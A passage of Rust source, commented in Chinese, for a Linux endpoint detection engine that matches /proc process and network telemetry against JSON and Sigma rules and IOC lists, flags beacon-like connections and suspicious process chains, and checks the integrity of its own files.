//! SSZ 原生版检测引擎：Linux 遥测（/proc 进程与网络、文件系统快照、自身完整性）、
//! 规则引擎（JSON + Sigma YAML）、IOC 匹配、行为关联、告警落盘与 Unix Socket IPC。
use crate::model::*;
use regex::RegexBuilder;
use serde::Deserialize;
use serde_json::json;
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet, VecDeque};
use std::io::{Read, Write};
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant, UNIX_EPOCH};

const BUILTIN_RULES_JSON: &str = include_str!("../assets/builtin_rules.json");
const BUILTIN_SIGMA_YML: &str = include_str!("../assets/sigma_builtin.yml");
const IOC_DOMAINS: &str = include_str!("../assets/ioc/domains.txt");
const IOC_IPS: &str = include_str!("../assets/ioc/ips.txt");
const IOC_HASHES: &str = include_str!("../assets/ioc/hashes.txt");
const IOC_PATHS: &str = include_str!("../assets/ioc/paths_regex.txt");
const IOC_README: &str = include_str!("../assets/ioc/README.md");

// ───────────────────────────── 数据目录与内置规则 ─────────────────────────────

pub fn seed_data_dir() {
    let _ = std::fs::create_dir_all(data_dir());
    let _ = std::fs::create_dir_all(rules_dir());
    let _ = std::fs::create_dir_all(sigma_dir());
    let _ = std::fs::create_dir_all(ioc_dir());
    let _ = std::fs::create_dir_all(logs_dir());
    let has_rule = std::fs::read_dir(rules_dir()).map(|mut it| it.next().is_some()).unwrap_or(false);
    if !has_rule {
        if let Ok(arr) = serde_json::from_str::<Vec<serde_json::Value>>(BUILTIN_RULES_JSON) {
            for v in arr {
                let id = v.get("id").and_then(|x| x.as_str()).unwrap_or("rule").to_string();
                if let Ok(pretty) = serde_json::to_string_pretty(&v) {
                    let _ = std::fs::write(rules_dir().join(format!("{id}.json")), pretty);
                }
            }
        }
    }
    let has_sigma = std::fs::read_dir(sigma_dir()).map(|mut it| it.next().is_some()).unwrap_or(false);
    if !has_sigma {
        let _ = std::fs::write(sigma_dir().join("builtin_sigma.yml"), BUILTIN_SIGMA_YML);
    }
    for (name, content) in [("domains.txt", IOC_DOMAINS), ("ips.txt", IOC_IPS), ("hashes.txt", IOC_HASHES), ("paths_regex.txt", IOC_PATHS), ("README.md", IOC_README)] {
        let p = ioc_dir().join(name);
        if !p.exists() { let _ = std::fs::write(p, content); }
    }
}

// ───────────────────────────── 简化 JSON 检测规则 ─────────────────────────────

#[derive(Clone, Debug, Deserialize)]
struct RuleCondition {
    #[serde(default)] field: String,
    #[serde(default = "default_op")] operator: String,
    #[serde(default)] value: Option<String>,
    #[serde(default)] values: Option<Vec<String>>,
}
fn default_op() -> String { "equals".into() }

#[derive(Clone, Debug, Deserialize)]
struct DetectionRule {
    #[serde(default)] id: String,
    #[serde(default)] name: String,
    #[serde(default = "default_sev")] severity: String,
    #[serde(default)] technique: Option<String>,
    #[serde(default)] description: Option<String>,
    #[serde(default, rename = "eventType")] event_type: String,
    #[serde(default)] conditions: Vec<RuleCondition>,
    #[serde(default)] filter: Vec<RuleCondition>,
    #[serde(default)] suggestions: Vec<String>,
}
fn default_sev() -> String { "medium".into() }

fn load_json_rules(dir: &Path) -> Vec<DetectionRule> {
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(dir) {
        let mut files: Vec<PathBuf> = rd.filter_map(|e| e.ok().map(|x| x.path())).collect();
        files.sort();
        for p in files {
            if p.extension().and_then(|s| s.to_str()) != Some("json") { continue; }
            if let Ok(raw) = std::fs::read_to_string(&p) {
                if let Ok(r) = serde_json::from_str::<DetectionRule>(&raw) {
                    if !r.event_type.is_empty() && !r.conditions.is_empty() { out.push(r); }
                }
            }
        }
    }
    if out.is_empty() {
        if let Ok(rs) = serde_json::from_str::<Vec<DetectionRule>>(BUILTIN_RULES_JSON) { out = rs; }
    }
    out
}

fn match_rule_condition(c: &RuleCondition, ev: &Event) -> bool {
    let val = ev.get(&c.field);
    let op = c.operator.to_lowercase();
    if op == "exists" { return !val.is_empty(); }
    match op.as_str() {
        "equals" => val.eq_ignore_ascii_case(c.value.as_deref().unwrap_or("")),
        "contains" => val.to_lowercase().contains(&c.value.as_deref().unwrap_or("").to_lowercase()),
        "startswith" => val.to_lowercase().starts_with(&c.value.as_deref().unwrap_or("").to_lowercase()),
        "endswith" => val.to_lowercase().ends_with(&c.value.as_deref().unwrap_or("").to_lowercase()),
        "regex" => RegexBuilder::new(c.value.as_deref().unwrap_or("")).case_insensitive(true).build().map(|r| r.is_match(&val)).unwrap_or(false),
        "in" => c.values.as_ref().map(|vs| vs.iter().any(|v| val.eq_ignore_ascii_case(v))).unwrap_or(false),
        "contains_any" => c.values.as_ref().map(|vs| { let low = val.to_lowercase(); vs.iter().any(|v| low.contains(&v.to_lowercase())) }).unwrap_or(false),
        _ => false,
    }
}

fn match_json_rule(rule: &DetectionRule, ev: &Event) -> bool {
    if !rule.event_type.eq_ignore_ascii_case(&ev.event_type) { return false; }
    if !rule.conditions.iter().all(|c| match_rule_condition(c, ev)) { return false; }
    if rule.filter.iter().any(|c| match_rule_condition(c, ev)) { return false; }
    true
}

#[derive(Clone, Debug)]
struct RawAlert {
    detector: String,
    severity: String,
    technique: String,
    message: String,
    suggestions: Vec<String>,
}

fn evaluate_json_rules(rules: &[DetectionRule], ev: &Event) -> Vec<RawAlert> {
    let mut out = Vec::new();
    for r in rules {
        if match_json_rule(r, ev) {
            out.push(RawAlert {
                detector: r.name.clone(),
                severity: r.severity.clone(),
                technique: r.technique.clone().unwrap_or_default(),
                message: ev.summary(),
                suggestions: r.suggestions.clone(),
            });
        }
    }
    out
}

// ───────────────────────────── Sigma YAML 规则 ─────────────────────────────

#[derive(Clone, Debug)]
struct SigmaFieldMatch {
    field: Option<String>,
    modifiers: Vec<String>,
    values: Vec<String>,
    mapped: bool,
}
#[derive(Clone, Debug)]
struct SigmaSelection {
    name: String,
    fields: Vec<SigmaFieldMatch>,
}
#[derive(Clone, Debug)]
struct SigmaRule {
    title: String,
    level: String,
    technique: String,
    description: String,
    event_type: String,
    selections: Vec<SigmaSelection>,
    condition: String,
    inert: bool,
}

fn sigma_category_to_event(cat: &str) -> Option<&'static str> {
    match cat.to_lowercase().as_str() {
        "process_creation" => Some("process.start"),
        "network_connection" => Some("network.connect"),
        "dns_query" => Some("dns.query"),
        "file_event" | "file_change" | "file_delete" => Some("file.write"),
        "image_load" => Some("image.load"),
        "ps_script" | "ps_module" => Some("script.block"),
        "service_installation" => Some("service.create"),
        "scheduled_task_creation" => Some("task.create"),
        "registry_event" | "registry_set" | "registry_add" | "registry_delete" => Some("registry.write"),
        _ => None,
    }
}

fn sigma_field_map(field: &str) -> (Option<&'static str>, bool) {
    match field.to_lowercase().as_str() {
        "image" => (Some("Process.Image"), true),
        "commandline" => (Some("Process.CommandLine"), true),
        "parentimage" => (Some("ParentImage"), true),
        "parentcommandline" => (None, false),
        "destinationip" => (Some("Network.DestinationIp"), true),
        "destinationport" => (Some("Network.DestinationPort"), true),
        "sourceip" => (Some("Network.SourceIp"), true),
        "sourceport" => (Some("Network.SourcePort"), true),
        "queryname" => (Some("Dns.QueryName"), true),
        "targetfilename" => (Some("File.TargetPath"), true),
        "imageloaded" => (Some("ImageLoad.ImageLoaded"), true),
        "servicename" => (Some("Service.ServiceName"), true),
        "servicefilename" => (Some("Service.ImagePath"), true),
        "taskname" => (Some("Task.TaskName"), true),
        "scriptblocktext" => (Some("Script.ScriptText"), true),
        "product" => (Some("Process.Name"), true),
        "user" | "integritylevel" | "hashes" | "imphash" => (None, false),
        _ => (None, false),
    }
}

fn yaml_get<'a>(v: &'a serde_yaml::Value, key: &str) -> Option<&'a serde_yaml::Value> {
    v.as_mapping()?.get(&serde_yaml::Value::String(key.to_string()))
}
fn yaml_strings(v: &serde_yaml::Value) -> Vec<String> {
    match v {
        serde_yaml::Value::String(s) => vec![s.clone()],
        serde_yaml::Value::Number(n) => vec![n.to_string()],
        serde_yaml::Value::Bool(b) => vec![b.to_string()],
        serde_yaml::Value::Sequence(seq) => seq.iter().flat_map(yaml_strings).collect(),
        _ => Vec::new(),
    }
}

fn parse_sigma_doc(doc: &str) -> Option<SigmaRule> {
    let root: serde_yaml::Value = serde_yaml::from_str(doc).ok()?;
    let title = yaml_get(&root, "title").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let level = yaml_get(&root, "level").and_then(|v| v.as_str()).unwrap_or("medium").to_lowercase();
    let description = yaml_get(&root, "description").and_then(|v| v.as_str()).unwrap_or("").to_string();
    let mut technique = String::new();
    if let Some(tags) = yaml_get(&root, "tags") {
        for t in yaml_strings(tags) {
            let low = t.to_lowercase();
            if let Some(rest) = low.strip_prefix("attack.t") {
                technique = format!("T{}", rest.to_uppercase());
                break;
            }
        }
    }
    let cat = yaml_get(&root, "logsource").and_then(|ls| yaml_get(ls, "category")).and_then(|v| v.as_str()).unwrap_or("");
    let event_type = sigma_category_to_event(cat)?.to_string();
    let detection = yaml_get(&root, "detection")?;
    let mut condition = String::new();
    let mut selections = Vec::new();
    let mut inert = false;
    if let Some(map) = detection.as_mapping() {
        for (k, v) in map {
            let name = k.as_str().unwrap_or("").to_string();
            if name == "condition" { condition = v.as_str().unwrap_or("").to_string(); continue; }
            if name == "timeframe" || name == "aggregation" { continue; }
            let Some(sel_map) = v.as_mapping() else { continue; };
            let mut fields = Vec::new();
            for (fk, fv) in sel_map {
                let rawkey = fk.as_str().unwrap_or("");
                let mut parts = rawkey.split('|');
                let field_name = parts.next().unwrap_or("").to_string();
                let modifiers: Vec<String> = parts.map(|s| s.to_lowercase()).collect();
                let (mapped_field, mapped) = sigma_field_map(&field_name);
                if !mapped { inert = true; }
                let values = yaml_strings(fv);
                if values.is_empty() { continue; }
                fields.push(SigmaFieldMatch { field: mapped_field.map(|s| s.to_string()), modifiers, values, mapped });
            }
            if !fields.is_empty() { selections.push(SigmaSelection { name, fields }); }
        }
    }
    if condition.is_empty() && selections.len() == 1 { condition = selections[0].name.clone(); }
    if selections.is_empty() || condition.is_empty() { return None; }
    Some(SigmaRule { title, level, technique, description, event_type, selections, condition, inert })
}

fn load_sigma_rules(dir: &Path) -> Vec<SigmaRule> {
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(dir) {
        let mut files: Vec<PathBuf> = rd.filter_map(|e| e.ok().map(|x| x.path())).collect();
        files.sort();
        for p in files {
            let ext = p.extension().and_then(|s| s.to_str()).unwrap_or("");
            if ext != "yml" && ext != "yaml" { continue; }
            if let Ok(raw) = std::fs::read_to_string(&p) {
                for doc in split_yaml_docs(&raw) {
                    if let Some(r) = parse_sigma_doc(&doc) { out.push(r); }
                }
            }
        }
    }
    if out.is_empty() {
        for doc in split_yaml_docs(BUILTIN_SIGMA_YML) {
            if let Some(r) = parse_sigma_doc(&doc) { out.push(r); }
        }
    }
    out
}
fn split_yaml_docs(raw: &str) -> Vec<String> {
    let mut docs = Vec::new();
    let mut cur = String::new();
    for line in raw.lines() {
        if line.trim() == "---" {
            if !cur.trim().is_empty() { docs.push(std::mem::take(&mut cur)); } else { cur.clear(); }
        } else { cur.push_str(line); cur.push('\n'); }
    }
    if !cur.trim().is_empty() { docs.push(cur); }
    docs
}

fn wildcard_match_ci(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.to_lowercase().chars().collect();
    let t: Vec<char> = text.to_lowercase().chars().collect();
    let mut memo = vec![vec![-1i8; t.len() + 1]; p.len() + 1];
    fn go(p: &[char], t: &[char], pi: usize, ti: usize, memo: &mut Vec<Vec<i8>>) -> bool {
        if memo[pi][ti] != -1 { return memo[pi][ti] == 1; }
        let res = if pi == p.len() { ti == t.len() }
        else if p[pi] == '*' { go(p, t, pi + 1, ti, memo) || (ti < t.len() && go(p, t, pi, ti + 1, memo)) }
        else if p[pi] == '?' { ti < t.len() && go(p, t, pi + 1, ti + 1, memo) }
        else { ti < t.len() && p[pi] == t[ti] && go(p, t, pi + 1, ti + 1, memo) };
        memo[pi][ti] = if res { 1 } else { 0 };
        res
    }
    go(&p, &t, 0, 0, &mut memo)
}

fn sigma_value_matches(value: &str, raw: &str, modifiers: &[String]) -> bool {
    if modifiers.iter().any(|m| m == "re") {
        return RegexBuilder::new(raw).case_insensitive(true).build().map(|r| r.is_match(value)).unwrap_or(false);
    }
    let low_val = value.to_lowercase();
    let low_raw = raw.to_lowercase();
    if raw.contains('*') || raw.contains('?') {
        return wildcard_match_ci(raw, value);
    }
    if modifiers.iter().any(|m| m == "contains") { return low_val.contains(&low_raw); }
    if modifiers.iter().any(|m| m == "startswith") { return low_val.starts_with(&low_raw); }
    if modifiers.iter().any(|m| m == "endswith") { return low_val.ends_with(&low_raw); }
    low_val == low_raw
}

fn sigma_selection_matches(sel: &SigmaSelection, ev: &Event) -> bool {
    for f in &sel.fields {
        if !f.mapped { return false; }
        let field = match &f.field { Some(x) => x.as_str(), None => return false };
        let val = ev.get(field);
        let require_all = f.modifiers.iter().any(|m| m == "all");
        if require_all {
            if !f.values.iter().all(|v| sigma_value_matches(&val, v, &f.modifiers)) { return false; }
        } else if !f.values.iter().any(|v| sigma_value_matches(&val, v, &f.modifiers)) { return false; }
    }
    true
}

struct CondParser<'a> {
    tokens: Vec<String>,
    pos: usize,
    matches: &'a HashMap<String, bool>,
    names: &'a [String],
}
impl<'a> CondParser<'a> {
    fn peek(&self) -> Option<&str> { self.tokens.get(self.pos).map(|s| s.as_str()) }
    fn next(&mut self) -> Option<String> { let t = self.tokens.get(self.pos).cloned(); if t.is_some() { self.pos += 1; } t }
    fn parse_or(&mut self) -> bool {
        let mut v = self.parse_and();
        while self.peek().map(|t| t.eq_ignore_ascii_case("or")).unwrap_or(false) { self.next(); let r = self.parse_and(); v = v || r; }
        v
    }
    fn parse_and(&mut self) -> bool {
        let mut v = self.parse_not();
        while self.peek().map(|t| t.eq_ignore_ascii_case("and")).unwrap_or(false) { self.next(); let r = self.parse_not(); v = v && r; }
        v
    }
    fn parse_not(&mut self) -> bool {
        if self.peek().map(|t| t.eq_ignore_ascii_case("not")).unwrap_or(false) { self.next(); !self.parse_not() } else { self.parse_primary() }
    }
    fn parse_primary(&mut self) -> bool {
        let Some(tok) = self.next() else { return false; };
        if tok == "(" {
            let v = self.parse_or();
            if self.peek() == Some(")") { self.next(); }
            return v;
        }
        let low = tok.to_lowercase();
        if (low == "all" || low == "any" || low.parse::<usize>().is_ok()) && self.peek().map(|t| t.eq_ignore_ascii_case("of")).unwrap_or(false) {
            self.next();
            let pat = self.next().unwrap_or_default().to_lowercase();
            let matched_names: Vec<&String> = self.names.iter().filter(|n| {
                let nl = n.to_lowercase();
                if let Some(prefix) = pat.strip_suffix('*') { nl.starts_with(prefix) } else { nl == pat }
            }).collect();
            let count = matched_names.iter().filter(|n| *self.matches.get(**n).unwrap_or(&false)).count();
            return match low.as_str() {
                "all" => !matched_names.is_empty() && count == matched_names.len(),
                "any" => count >= 1,
                _ => { let need: usize = low.parse().unwrap_or(1); count >= need }
            };
        }
        *self.matches.get(&tok).or_else(|| self.matches.iter().find(|(k, _)| k.eq_ignore_ascii_case(&tok)).map(|(_, v)| v)).unwrap_or(&false)
    }
}

fn eval_sigma_condition(rule: &SigmaRule, matches: &HashMap<String, bool>) -> bool {
    let names: Vec<String> = rule.selections.iter().map(|s| s.name.clone()).collect();
    let cond = rule.condition.replace('(', " ( ").replace(')', " ) ");
    let tokens: Vec<String> = cond.split_whitespace().map(|s| s.to_string()).collect();
    let mut p = CondParser { tokens, pos: 0, matches, names: &names };
    p.parse_or()
}

fn evaluate_sigma(rules: &[SigmaRule], ev: &Event) -> Vec<RawAlert> {
    let mut out = Vec::new();
    for r in rules {
        if !r.event_type.eq_ignore_ascii_case(&ev.event_type) { continue; }
        let mut matches = HashMap::new();
        for s in &r.selections { matches.insert(s.name.clone(), sigma_selection_matches(s, ev)); }
        if eval_sigma_condition(r, &matches) {
            out.push(RawAlert {
                detector: format!("Sigma: {}", if r.title.is_empty() { "Sigma 规则" } else { &r.title }),
                severity: if r.level.is_empty() { "medium".into() } else { r.level.clone() },
                technique: r.technique.clone(),
                message: if r.description.is_empty() { ev.summary() } else { format!("{}（{}）", ev.summary(), r.description) },
                suggestions: vec!["按 Sigma 规则核对命令与进程上下文".into(), "确认非预期行为后可终止进程".into()],
            });
        }
    }
    out
}

// ───────────────────────────── IOC 匹配 ─────────────────────────────

#[derive(Clone, Debug, Default)]
struct IocSet {
    domains: Vec<String>,
    ips: HashSet<String>,
    hashes: HashSet<String>,
    path_regexes: Vec<regex::Regex>,
    total: usize,
}
fn read_ioc_lines(p: &Path) -> Vec<String> {
    std::fs::read_to_string(p).unwrap_or_default().lines()
        .map(|l| l.trim()).filter(|l| !l.is_empty() && !l.starts_with('#')).map(|s| s.to_string()).collect()
}
fn load_ioc() -> IocSet {
    let mut s = IocSet::default();
    for d in read_ioc_lines(&ioc_dir().join("domains.txt")) { s.domains.push(d.to_lowercase()); }
    for ip in read_ioc_lines(&ioc_dir().join("ips.txt")) { s.ips.insert(ip); }
    for h in read_ioc_lines(&ioc_dir().join("hashes.txt")) { s.hashes.insert(h.to_lowercase()); }
    for p in read_ioc_lines(&ioc_dir().join("paths_regex.txt")) {
        if let Ok(r) = RegexBuilder::new(&p).case_insensitive(true).build() { s.path_regexes.push(r); }
    }
    s.total = s.domains.len() + s.ips.len() + s.hashes.len() + s.path_regexes.len();
    s
}
fn ioc_label(ev: &Event) -> String {
    if ev.pid > 0 { format!("{} (PID {})", if ev.process_name.is_empty() { "未知进程" } else { &ev.process_name }, ev.pid) }
    else { "文件监控".into() }
}
fn evaluate_ioc(ioc: &IocSet, ev: &Event) -> Vec<RawAlert> {
    let mut out = Vec::new();
    if ev.event_type == "dns.query" && !ev.query_name.is_empty() {
        let host = ev.query_name.trim().trim_end_matches('.').to_lowercase();
        if let Some(d) = ioc.domains.iter().find(|d| host == **d || host.ends_with(&format!(".{d}"))) {
            out.push(RawAlert { detector: "IOC 匹配".into(), severity: "critical".into(), technique: "T1071.004".into(),
                message: format!("DNS 查询命中 IOC 域名 {d}（{}）", ioc_label(ev)),
                suggestions: vec!["立即隔离发起进程".into(), "将该域名加入封锁并排查同源外连".into()] });
        }
    }
    if ev.event_type == "network.connect" && ioc.ips.contains(&ev.dest_ip) {
        out.push(RawAlert { detector: "IOC 匹配".into(), severity: "critical".into(), technique: "T1071".into(),
            message: format!("外连命中 IOC 地址 {}（{}）", ev.dest_ip, ioc_label(ev)),
            suggestions: vec!["立即隔离主机网络".into(), "终止发起进程".into()] });
    }
    if !ioc.path_regexes.is_empty() {
        let candidates: Vec<&str> = [ev.target_path.as_str(), ev.image.as_str(), ev.commandline.as_str()]
            .into_iter().filter(|s| !s.is_empty()).collect();
        for rx in &ioc.path_regexes {
            if let Some(hit) = candidates.iter().find(|c| rx.is_match(c)) {
                out.push(RawAlert { detector: "IOC 匹配".into(), severity: "high".into(), technique: "T1036".into(),
                    message: format!("路径命中 IOC 规则 /{}/（{}）", rx.as_str(), hit),
                    suggestions: vec!["隔离相关文件".into(), "确认进程是否可信".into()] });
                break;
            }
        }
    }
    if !ioc.hashes.is_empty() && !ev.file_hash.is_empty() && ev.event_type == "file.write" {
        let h = ev.file_hash.to_lowercase();
        if ioc.hashes.contains(&h) {
            out.push(RawAlert { detector: "IOC 匹配".into(), severity: "critical".into(), technique: "T1105".into(),
                message: format!("文件哈希命中 IOC {h}（{}）", ev.target_path),
                suggestions: vec!["立即隔离该文件".into(), "终止相关进程".into()] });
        }
    }
    out
}

// ───────────────────────────── 行为关联检测 ─────────────────────────────

struct Correlation {
    conns: HashMap<(i32, String, u16), VecDeque<Instant>>,
    suppress: HashMap<(i32, String, u16), Instant>,
    suspicious_pids: HashSet<i32>,
    chain_alerted: HashSet<i32>,
    events_seen: HashSet<String>,
}
impl Correlation {
    fn new() -> Self { Self { conns: HashMap::new(), suppress: HashMap::new(), suspicious_pids: HashSet::new(), chain_alerted: HashSet::new(), events_seen: HashSet::new() } }
    fn on_event(&mut self, ev: &Event) -> Vec<RawAlert> {
        let mut out = Vec::new();
        if ev.event_type == "network.connect" {
            let loopback = ev.dest_ip.starts_with("127.") || ev.dest_ip == "0.0.0.0" || ev.dest_ip == "::1" || ev.dest_ip == "::" || ev.dest_ip.is_empty();
            if !loopback && ev.dest_port > 0 && ev.pid > 0 {
                let key = (ev.pid, ev.dest_ip.clone(), ev.dest_port);
                let q = self.conns.entry(key.clone()).or_default();
                let now = Instant::now();
                q.push_back(now);
                while q.front().map(|t| now.duration_since(*t) > Duration::from_secs(60)).unwrap_or(false) { q.pop_front(); }
                let count = q.len();
                if count >= 8 && !self.suppress.get(&key).map(|t| now.duration_since(*t) < Duration::from_secs(30)).unwrap_or(false) {
                    self.suppress.insert(key.clone(), now);
                    self.suspicious_pids.insert(ev.pid);
                    out.push(RawAlert { detector: "关联检测".into(), severity: "high".into(), technique: "T1071".into(),
                        message: format!("疑似 beacon 心跳：{} (PID {}) 在 60s 内对 {}:{} 发起 {}+ 次连接", ev.process_name, ev.pid, ev.dest_ip, ev.dest_port, 8),
                        suggestions: vec!["核实该外连是否为正常心跳/更新".into(), "如非预期立即终止进程并封禁目标地址".into()] });
                }
            }
        }
        if ev.event_type == "process.start" && ev.ppid > 0 {
            if self.suspicious_pids.contains(&ev.ppid) && !self.chain_alerted.contains(&ev.pid) {
                self.chain_alerted.insert(ev.pid);
                self.suspicious_pids.insert(ev.pid);
                out.push(RawAlert { detector: "关联检测".into(), severity: "high".into(), technique: "T1059".into(),
                    message: format!("跨进程攻击链：可疑进程 PID {} 启动子进程 {} (PID {}) — {}", ev.ppid, ev.process_name, ev.pid, ev.commandline),
                    suggestions: vec!["沿攻击链核查父进程行为".into(), "终止整个进程树".into()] });
            }
        }
        let _ = &mut self.events_seen;
        out
    }
}

// ───────────────────────────── 自身完整性监控 ─────────────────────────────

struct SelfIntegrity {
    baseline: HashMap<String, String>,
    watched_dirs: Vec<PathBuf>,
    exe: Option<PathBuf>,
}
impl SelfIntegrity {
    fn new() -> Self {
        let mut s = Self { baseline: HashMap::new(), watched_dirs: vec![rules_dir(), sigma_dir(), ioc_dir()], exe: std::env::current_exe().ok() };
        s.baseline = s.snapshot();
        s
    }
    fn snapshot(&self) -> HashMap<String, String> {
        let mut out = HashMap::new();
        for d in &self.watched_dirs {
            if let Ok(rd) = std::fs::read_dir(d) {
                for e in rd.flatten() {
                    let p = e.path();
                    if p.is_dir() { continue; }
                    if let Some(h) = hash_file(&p, 8 * 1024 * 1024) { out.insert(p.to_string_lossy().to_string(), h); }
                }
            }
        }
        if let Some(exe) = &self.exe {
            if let Some(h) = hash_file(exe, 64 * 1024 * 1024) { out.insert(exe.to_string_lossy().to_string(), h); }
        }
        out
    }
    fn check(&mut self) -> Vec<String> {
        let now = self.snapshot();
        let mut changed = Vec::new();
        for (p, h) in &now {
            if self.baseline.get(p) != Some(h) { changed.push(if self.baseline.contains_key(p) { format!("修改 {p}") } else { format!("新增 {p}") }); }
        }
        for p in self.baseline.keys() {
            if !now.contains_key(p) { changed.push(format!("删除 {p}")); }
        }
        changed.sort(); changed.dedup();
        self.baseline = now;
        changed
    }
}
fn hash_file(p: &Path, limit: u64) -> Option<String> {
    let meta = std::fs::metadata(p).ok()?;
    if !meta.is_file() || meta.len() > limit { return None; }
    let mut f = std::fs::File::open(p).ok()?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 65536];
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 { break; }
        hasher.update(&buf[..n]);
    }
    Some(hex::encode(hasher.finalize()))
}

// ───────────────────────────── Linux 遥测采集 ─────────────────────────────

#[derive(Clone, Debug)]
struct ProcInfo {
    pid: i32,
    ppid: i32,
    name: String,
    image: String,
    cmdline: String,
    uid: String,
    ancestry: Vec<ProcRef>,
}

struct ProcessMonitor {
    current: HashMap<i32, ProcInfo>,
    history: HashMap<i32, ProcInfo>,
    history_order: VecDeque<i32>,
}
impl ProcessMonitor {
    fn new() -> Self { Self { current: HashMap::new(), history: HashMap::new(), history_order: VecDeque::new() } }
    fn scan_proc(pid: i32) -> Option<(i32, String, String, String, String)> {
        let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
        let l = stat.find('(')?;
        let r = stat.rfind(')')?;
        let comm = stat[l + 1..r].to_string();
        let rest: Vec<&str> = stat[r + 2..].split_whitespace().collect();
        let ppid = rest.get(1).and_then(|s| s.parse::<i32>().ok()).unwrap_or(0);
        let cmdline_raw = std::fs::read(format!("/proc/{pid}/cmdline")).unwrap_or_default();
        let cmdline: String = cmdline_raw.split(|&b| b == 0).filter(|s| !s.is_empty()).map(|s| String::from_utf8_lossy(s).to_string()).collect::<Vec<_>>().join(" ");
        let image = std::fs::read_link(format!("/proc/{pid}/exe")).map(|p| p.to_string_lossy().to_string()).unwrap_or_default();
        let status = std::fs::read_to_string(format!("/proc/{pid}/status")).unwrap_or_default();
        let uid = status.lines().find(|l| l.starts_with("Uid:")).and_then(|l| l.split_whitespace().nth(1)).unwrap_or("").to_string();
        Some((ppid, comm, image, cmdline.chars().take(2048).collect(), uid))
    }
    fn snapshot_current(&self) -> HashMap<i32, ProcInfo> { self.current.clone() }
    fn build_ancestry(&self, ppid: i32, name: &str, image: &str) -> Vec<ProcRef> {
        let mut chain = Vec::new();
        let mut cur = ppid;
        let mut guard = 0;
        while cur > 0 && guard < 32 {
            let p = self.history.get(&cur).or_else(|| self.current.get(&cur));
            let Some(p) = p else { break; };
            chain.push(ProcRef { pid: p.pid, name: p.name.clone(), image: p.image.clone() });
            if p.ppid == cur { break; }
            cur = p.ppid;
            guard += 1;
        }
        chain.reverse();
        chain.push(ProcRef { pid: 0, name: name.to_string(), image: image.to_string() });
        chain
    }
    fn init_baseline(&mut self) {
        let pids = list_pids();
        for pid in pids {
            if let Some((ppid, comm, image, cmdline, uid)) = Self::scan_proc(pid) {
                let info = ProcInfo { pid, ppid, name: comm, image, cmdline, uid, ancestry: Vec::new() };
                self.current.insert(pid, info.clone());
                self.remember(pid, info);
            }
        }
    }
    fn remember(&mut self, pid: i32, info: ProcInfo) {
        self.history.insert(pid, info);
        self.history_order.push_back(pid);
        while self.history_order.len() > 4096 {
            if let Some(old) = self.history_order.pop_front() {
                if !self.current.contains_key(&old) { self.history.remove(&old); }
            }
        }
    }
    fn scan(&mut self) -> Vec<Event> {
        let mut events = Vec::new();
        let pids: HashSet<i32> = list_pids().into_iter().collect();
        // 新进程
        for &pid in &pids {
            if self.current.contains_key(&pid) { continue; }
            let Some((ppid, comm, image, cmdline, uid)) = Self::scan_proc(pid) else { continue; };
            let mut ancestry = self.build_ancestry(ppid, &comm, &image);
            if let Some(last) = ancestry.last_mut() { last.pid = pid; }
            let info = ProcInfo { pid, ppid, name: comm.clone(), image: image.clone(), cmdline: cmdline.clone(), uid: uid.clone(), ancestry: ancestry.clone() };
            let mut ev = Event::new("process.start");
            ev.pid = pid; ev.ppid = ppid; ev.process_name = comm; ev.image = image; ev.commandline = cmdline; ev.user = uid; ev.ancestry = ancestry;
            events.push(ev);
            self.current.insert(pid, info.clone());
            self.remember(pid, info);
        }
        // 退出进程
        let gone: Vec<i32> = self.current.keys().copied().filter(|p| !pids.contains(p)).collect();
        for pid in gone {
            if let Some(info) = self.current.remove(&pid) {
                let mut ev = Event::new("process.stop");
                ev.pid = pid; ev.ppid = info.ppid; ev.process_name = info.name; ev.image = info.image; ev.commandline = info.cmdline; ev.user = info.uid; ev.ancestry = info.ancestry;
                events.push(ev);
            }
        }
        events
    }
    fn get(&self, pid: i32) -> Option<&ProcInfo> { self.current.get(&pid).or_else(|| self.history.get(&pid)) }
}

fn list_pids() -> Vec<i32> {
    std::fs::read_dir("/proc").ok().map(|rd| rd.filter_map(|e| e.ok()).filter_map(|e| e.file_name().to_string_lossy().parse::<i32>().ok()).collect()).unwrap_or_default()
}

struct NetworkMonitor {
    seen: HashSet<String>,
    inode_owner: HashMap<u64, i32>,
}
impl NetworkMonitor {
    fn new() -> Self { Self { seen: HashSet::new(), inode_owner: HashMap::new() } }
    fn owner_of_inode(&mut self, inode: u64) -> Option<i32> {
        if let Some(pid) = self.inode_owner.get(&inode) { return Some(*pid); }
        for pid in list_pids() {
            if let Ok(rd) = std::fs::read_dir(format!("/proc/{pid}/fd")) {
                for e in rd.flatten() {
                    if let Ok(target) = std::fs::read_link(e.path()) {
                        let s = target.to_string_lossy();
                        if let Some(rest) = s.strip_prefix("socket:[") {
                            if let Some(num) = rest.strip_suffix(']').and_then(|x| x.parse::<u64>().ok()) {
                                self.inode_owner.insert(num, pid);
                                if num == inode { return Some(pid); }
                            }
                        }
                    }
                }
            }
        }
        None
    }
    fn scan(&mut self, pm: &ProcessMonitor) -> Vec<Event> {
        let mut events = Vec::new();
        for (file, v6) in [("/proc/net/tcp", false), ("/proc/net/tcp6", true)] {
            let Ok(raw) = std::fs::read_to_string(file) else { continue; };
            for line in raw.lines().skip(1) {
                let cols: Vec<&str> = line.split_whitespace().collect();
                if cols.len() < 10 { continue; }
                let state = cols[3];
                if state != "01" && state != "02" && state != "03" { continue; }
                let Some((lip, lport)) = parse_proc_addr(cols[1], v6) else { continue; };
                let Some((rip, rport)) = parse_proc_addr(cols[2], v6) else { continue; };
                if rport == 0 || rip == "0.0.0.0" || rip == "::" { continue; }
                let Ok(inode) = cols[9].parse::<u64>() else { continue; };
                if inode == 0 { continue; }
                let key = format!("{inode}:{lip}:{lport}:{rip}:{rport}");
                if self.seen.contains(&key) { continue; }
                let Some(pid) = self.owner_of_inode(inode) else { continue; };
                self.seen.insert(key);
                let Some(info) = pm.get(pid) else { continue; };
                let mut ev = Event::new("network.connect");
